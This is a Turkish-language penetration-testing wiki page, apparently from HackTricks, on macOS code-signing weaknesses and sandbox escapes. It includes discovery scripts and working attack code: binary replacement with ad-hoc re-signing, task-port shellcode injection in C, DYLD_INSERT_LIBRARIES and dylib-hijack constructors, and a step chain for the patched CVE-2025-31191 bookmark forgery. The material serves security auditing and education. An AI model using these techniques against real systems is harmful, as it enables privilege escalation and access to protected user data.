# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>macOS Kod İmzalama Zayıflıkları ve Sandbox Kaçışları

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Ad-Hoc İmzalı İkili Dosyalar

### <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

**Ad-hoc imzalama** (`CS_ADHOC`), **sertifika zinciri olmayan** bir kod imzası oluşturur. İmzalanmış kodun hash’ini yine de hesaplar; böylece doğrulama değişiklikleri tespit edebilir, ancak başka bir bileşenin kimliğini doğrulayabileceği bir geliştirici kimliği sağlamaz. Yürütülebilir dosyanın değiştirilip yeniden imzalanması farklı bir CodeDirectory/CDHash üretir.<sup>[[1]](#references)[[4]](#references)</sup>

Apple Silicon Mac’lerde tüm yürütülebilir dosyalar en azından ad-hoc imza gerektirir. Bu nedenle birçok geliştirme aracında, Homebrew paketinde ve üçüncü taraf yardımcı programda ad-hoc imzalarla karşılaşırsınız.

### <span class="translation-source-anchor" id="why-this-matters"></span>Bunun Önemi

- **Doğrulanabilir imzalayan kimliği yoktur** — yalnızca bir yolu, ad-hoc durumunu veya sabitlenmemiş bir tanımlayıcıyı kabul eden denetimler, ikili dosyayı kimin ürettiğini belirleyemez.
- **Ayrıcalıklı konumlardaki** (FDA, daemon’lar, yardımcılar) üçüncü taraf ad-hoc ikili dosyaları, dosyaları veya üst dizinleri yazılabilir olduğunda öncelikli hedeflerdir.
- CDHash, belirlenmiş gereksinim veya gereksinime dayalı bir TCC denetimi değiştirme işlemini **fark eder**. Yol tabanlı bir ilke fark etmeyebilir; yeniden imzalama sonrasında iznin geçerliliğini koruduğunu varsaymak yerine gerçek gereksinimi inceleyin ve izni yeniden test edin.

### <span class="translation-source-anchor" id="discovery"></span>Keşif

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Saldırı: İkili Dosyanın Değiştirilmesi

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Hata Ayıklanabilir Süreçler (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Temel Bilgiler

**`com.apple.security.get-task-allow`** yetkisi (veya `CS_GET_TASK_ALLOW` bayrağı), Hardened Runtime normalde bunu engelleyecek olsa bile, yetkili bir hata ayıklayıcının süreç görev portunu almasına izin verir. Başarılı bir hata ayıklayıcı belleği okuyabilir, yazmaçları değiştirebilir, kod enjekte edebilir ve yürütmeyi denetleyebilir.<sup>[[3]](#references)</sup>

Bu, **yalnızca geliştirme derlemeleri** için tasarlanmıştır. Ancak bazı üçüncü taraf ikili dosyaları bu yetkiyle üretime sunulur.

> [!CAUTION]
> `get-task-allow` içeren bir üretim ikili dosyası, istismar için güçlü bir araçtır. `taskgated`, çağıranın kimliği, sandbox, hata ayıklayıcı yetkileri ve Developer Tools yetkilendirmesi, belirli bir istemcinin görev portunu alıp alamayacağını hâlâ etkiler; hem `lldb`/`debugserver` hem de hedeflenen enjektörle test edin. Bağlantı kurulduğunda, enjekte edilen kod hedefin yetkileri, TCC izinleri ve güvenlik bağlamıyla çalışır.

### <span class="translation-source-anchor" id="discovery-1"></span>Keşif

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="saldırı-task-port-injection"></span><span class="translation-source-anchor" id="attack-task-port-injection"></span>Saldırı: Görev Portu Enjeksiyonu

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="library-validation-yok--dyld-environment"></span><span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Kitaplık Doğrulaması Yok + DYLD Ortamı

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Çalışma Zamanında Kitaplık Doğrulamasını Temizleme

Özel yetki **`com.apple.private.security.clear-library-validation`**, süreç başlatılırken kitaplık doğrulamasını devre dışı bırakmaz. Bunun yerine, sürecin çalışma zamanında kendi üzerinde `csops(..., CS_OPS_CLEAR_LV, ...)` çağrısı yapmasına izin verir. XNU, çağıran bu yetkiye sahip olduğu ve işleyicinin ek denetimlerini karşıladığı takdirde `CS_REQUIRE_LV | CS_FORCED_LV` bayraklarını temizler. Sonuç olarak bir süreç, ancak kitaplık doğrulamasını temizleyen kod yoluna ulaştıktan sonra kitaplık enjeksiyonu için uygun bir hedef hâline gelebilir.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Tehlikeli Birleşim

Bir ikili dosyada aşağıdakilerin **ikisi de** varsa:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (herhangi bir dylib yükler)
- `com.apple.security.cs.allow-dyld-environment-variables` (DYLD ortam değişkenlerini kabul eder)

Bu, kod enjeksiyonu açısından yüksek değerli bir birleşimdir; çünkü Hardened Runtime hem güvenilmeyen kitaplığa hem de DYLD ortam değişkenine izin verir. Başlatma bağlamı yine de DYLD değişkenlerini temizleyebilir (örneğin, korumalı veya ayrıcalıklı yürütme yollarında); bu nedenle, bu yetki çiftini koşulsuz kabul etmek yerine tam çağrıyı doğrulayın.

### <span class="translation-source-anchor" id="discovery-2"></span>Keşif

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="saldırı-dyld_insert_libraries-injection"></span><span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Saldırı: DYLD_INSERT_LIBRARIES Enjeksiyonu

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-geçici-istisnaları"></span><span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Sandbox İçin Geçici İstisnalar

### <span class="translation-source-anchor" id="sandboxu-nasıl-zayıflatırlar"></span><span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Sandbox'ı Nasıl Zayıflatırlar

Sandbox için geçici istisnalar (`com.apple.security.temporary-exception.*`), App Sandbox'ta delikler açar:<sup>[[2]](#references)</sup>

| İstisna | İzin Verdiği Şey |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Sistem genelindeki XPC/Mach servislerine bağlanma |
| `temporary-exception.files.absolute-path.read-write` | Uygulama kapsayıcısının dışındaki dosyaları okuma/yazma |
| `temporary-exception.iokit-user-client-class` | IOKit kullanıcı-istemci bağlantıları açma |
| `temporary-exception.shared-preference.read-only` | Diğer uygulamaların tercihlerini okuma |
| `temporary-exception.files.home-relative-path.read-write` | `~` konumuna göreli yolları kullanma |

### <span class="translation-source-anchor" id="mach-lookup-istisnaları--sandbox-escape-primitive"></span><span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Mach-Lookup İstisnaları = Sandbox'tan Kaçış Primitifi

En tehlikeli istisna **mach-lookup**'tır — sandbox'a alınmış bir uygulamanın ayrıcalıklı daemon'larla iletişim kurmasına olanak tanır:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="saldırı-sandbox-escape-via-mach-lookup"></span><span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Saldırı: Mach-Lookup ile Sandbox'tan Kaçış

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Kod İmzalama Denetimleri XPC İstemci Bütünlüğü Anlamına Gelmez

Bir XPC hizmeti, denetim belirtecinden kod imzalama durumunu çıkararak ve bir Apple **platform ikilisini** veya `CS_REQUIRE_LV`/`CS_FORCED_LV` taşıyan bir istemciyi kabul ederek bağlantının kimliğini doğrulayabilir. Bu testler, yürütülebilir dosyayı ve seçili süreç bayraklarını tanımlar; geçerli adres alanının yalnızca güvenilir kod içerdiğini kanıtlamaz. ImageCapture hizmetlerine yönelik araştırmalar, `/bin/ls` gibi enjeksiyona açık bir Apple ikilisinin `DYLD_INSERT_LIBRARIES` aracılığıyla saldırganın dylib’ini yükleyip ardından platform istemcisi olarak bağlanabildiğini gösterdi. Kütüphane doğrulama bayraklarına yönelik bir takip denetimi de Apple, macOS 15’te hizmetin özel yetkilendirme yetkisini zorunlu kılacak şekilde değişiklik yapmadan önce atlatıldı.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Ofansif Denetim İş Akışı

1. `listener:shouldAcceptNewConnection:` (veya eşdeğer düşük seviyeli XPC işleyicisini) tersine mühendislikle inceleyin ve yalnızca `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` veya `CS_FORCED_LV` temelinde verilen kararları belirleyin.
2. Protokolü konuşabilen Apple imzalı istemcileri sıralayın, ardından Hardened Runtime’ı ve yetkileri inceleyin. Tek başına bir platform imzası, DYLD enjeksiyonunun engellendiğinin kanıtı değildir.
3. Adayı **hedef macOS derlemesinde** test edin. Bir kurucu dylib yükleniyorsa, denetim belirtecinin kabul edilen platform sürecine ait olması için hizmet bağlantısını bu kurucudan gerçekleştirin.
4. Her satıcı yamasını yeniden test edin: aynı yetkilendirme kararına başka bir değiştirilebilir süreç durumu bayrağı eklemek, confused-deputy ilkelini ortadan kaldırmayabilir.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> DYLD davranışı, AMFI politikası ve servis tarafındaki kontroller macOS sürümleri arasında değişir. Tamamen güncellenmiş bir ana bilgisayarda başarısız olması, aynı zincirin güvenlik açığı bulunan sürümde de başarısız olduğunu kanıtlamaz.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Güvenlik Kapsamlı Yer İmi Sahteciliği (CVE-2025-31191)

Güvenlik kapsamlı yer imleri, kullanıcının dosya seçimini sonraki uygulama başlatmalarında da korur. Bir sandbox uzantısı önyüklemeye bağlı olduğundan, `ScopedBookmarkAgent` bu uzantıyı doğrular ve uzun ömürlü, HMAC ile kimliği doğrulanmış bir yer imi oluşturur; uygulama daha sonra bu yer imini sunduğunda aracı yer imini doğrular ve yeni bir sandbox uzantısı verir. İmzalama sırrı giriş anahtar zincirinde saklanır ve paket tanımlayıcısı kullanılarak uygulamaya özgü bir anahtar türetilir.<sup>[[7]](#references)</sup>

Etkilenen sistemlerde anahtar zinciri ACL’si, güvenilmeyen bir işlemin `com.apple.scopedbookmarksagent.xpc` sırrını **okumasını** engelliyor, ancak silmesini engellemiyordu. Ele geçirilmiş sandbox’lı bir uygulama, öğeyi bilinen bir sır ve saldırganın kontrolündeki bir ACL ile değiştirebilir, uygulamaya özgü HMAC anahtarını türetebilir, yazılabilir kapsayıcı yer imi plist’inde sahte girdiler oluşturabilir ve `ScopedBookmarkAgent`’tan bunları dosya erişim uzantılarına dönüştürmesini isteyebilirdi. Böylece güvenlik kapsamlı yer imleri kullanan her sandbox’lı uygulama, ek bir dosya seçici etkileşimi olmadan keyfî dosyalara erişim sağlayabilecek olası bir sandbox kaçışına dönüşüyordu. Apple, sorunu 31 Mart 2025 tarihli güvenlik güncellemelerinde düzeltti.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Triage ve Saldırı Zinciri

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Güvenlik açığı bulunan bir ana makinedeki istismar sırası şöyledir:

1. Kalıcı kapsamlı yer işaretleri kullanan korumalı bir uygulamanın içinde kod yürütme elde edin.
2. Aracının keychain imzalama öğesini bilinen bir sır ve izin verici bir ACL ile değiştirin.
3. `HMAC-SHA256(key=known_secret, data=bundle_id)` hesaplayın ve uygulamanın yazılabilir yer işareti deposunda kullanışlı bir yol için sahte bir yer işareti oluşturun.
4. Uygulamanın normal yer işareti çözümleme yolunu tetikleyin; böylece `ScopedBookmarkAgent` bir sandbox uzantısı döndürür.
5. Yeni dosya erişimini kullanarak, bu kullanıcının erişebildiği sandbox dışı bir yürütme veya veri hedefinin üzerine yazın.

Bu, **yamalanmış sürüm tekniğidir**: Güven sınırını anlamak ve yamalanmamış sistemleri değerlendirmek için kullanın; güncel sürümlerde bulunduğunu varsaymayın. Güncel testlerde, yer işareti ayrıştırmaya, kimlik bağlamaya, keychain öğelerinin yaşam döngüsüne ve aracının etrafındaki confused-deputy davranışına odaklanın.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Özel Apple Yetkilendirmeleri

### <span class="translation-source-anchor" id="what-they-are"></span>Bunlar Nedir?

`com.apple.private.*` önekiyle başlayan yetkilendirmeler, belgelenmemiş veya üçüncü taraf geliştiricilere sunulmayan **Apple içi API’lere** erişim sağlar. Özel yetkilendirmelere sahip üçüncü taraf ikililer, bunları kurumsal sertifika, MDM veya App Store dışı dağıtım yoluyla edinmiştir.

### <span class="translation-source-anchor" id="tehlikeli-private-entitlements"></span><span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Tehlikeli Özel Yetkilendirmeler

| Yetkilendirme | Yetenek |
|---|---|
| `com.apple.private.tcc.manager` | TCC veritabanının tamamını okuma/yazma |
| `com.apple.private.tcc.allow` | Belirli TCC hizmetlerine erişim |
| `com.apple.private.security.no-sandbox` | Sandbox olmadan çalıştırma |
| `com.apple.private.iokit` | IOKit sürücülerine doğrudan erişim |
| `com.apple.private.kernel.\*` | Kernel arayüzüne erişim |
| `com.apple.private.xpc.launchd.job-label` | launchd işlerini kaydetme/yönetme |
| `com.apple.rootless.install` | SIP korumalı yollara yazma |

### <span class="translation-source-anchor" id="discovery-3"></span>Keşif

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Özel Sandbox Profilleri (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Bunlar Nedir?

İkili dosyalar, SBPL (Seatbelt Profile Language) ile yazılmış **özel sandbox profilleriyle** birlikte sunulabilir. Bu profiller, varsayılan App Sandbox’tan daha kısıtlayıcı YA DA **daha izin verici** olabilir.

### <span class="translation-source-anchor" id="custom-profiles-denetimi"></span><span class="translation-source-anchor" id="auditing-custom-profiles"></span>Özel Profilleri Denetleme

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Yazılabilir Kütüphane Yolları

### <span class="translation-source-anchor" id="bunlar-nedir-2"></span><span class="translation-source-anchor" id="what-they-are-2"></span>Nedirler

Bir ikili dosya, mevcut kullanıcının **yazabildiği** bir yoldan dinamik bir kütüphane yüklediğinde, kütüphane kötü amaçlı kodla değiştirilebilir.

### <span class="translation-source-anchor" id="discovery-4"></span>Keşif

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="saldırı-dylib-replacement"></span><span class="translation-source-anchor" id="attack-dylib-replacement"></span>Saldırı: Dylib Değiştirme

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Apple Developer — Kod İmzalama Kılavuzu](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Uygulama Korumalı Alanı](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Yetkiler](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (`CS_OPS_*` işlemleri ve `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (`csops` / `CS_OPS_CLEAR_LV` işleyicisi)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [macOS Korumalı Alanından Kaçışlarda Yeni Bir Dönem: Gözden Kaçan Bir Saldırı Yüzeyinin İncelenmesi ve 10'dan Fazla Yeni Güvenlik Açığının Keşfi](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [CVE-2025-31191'in Analizi: macOS'ta güvenlik kapsamlı yer işaretlerine dayalı bir korumalı alan kaçışı](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
{{#include ../../../banners/hacktricks-training.md}}
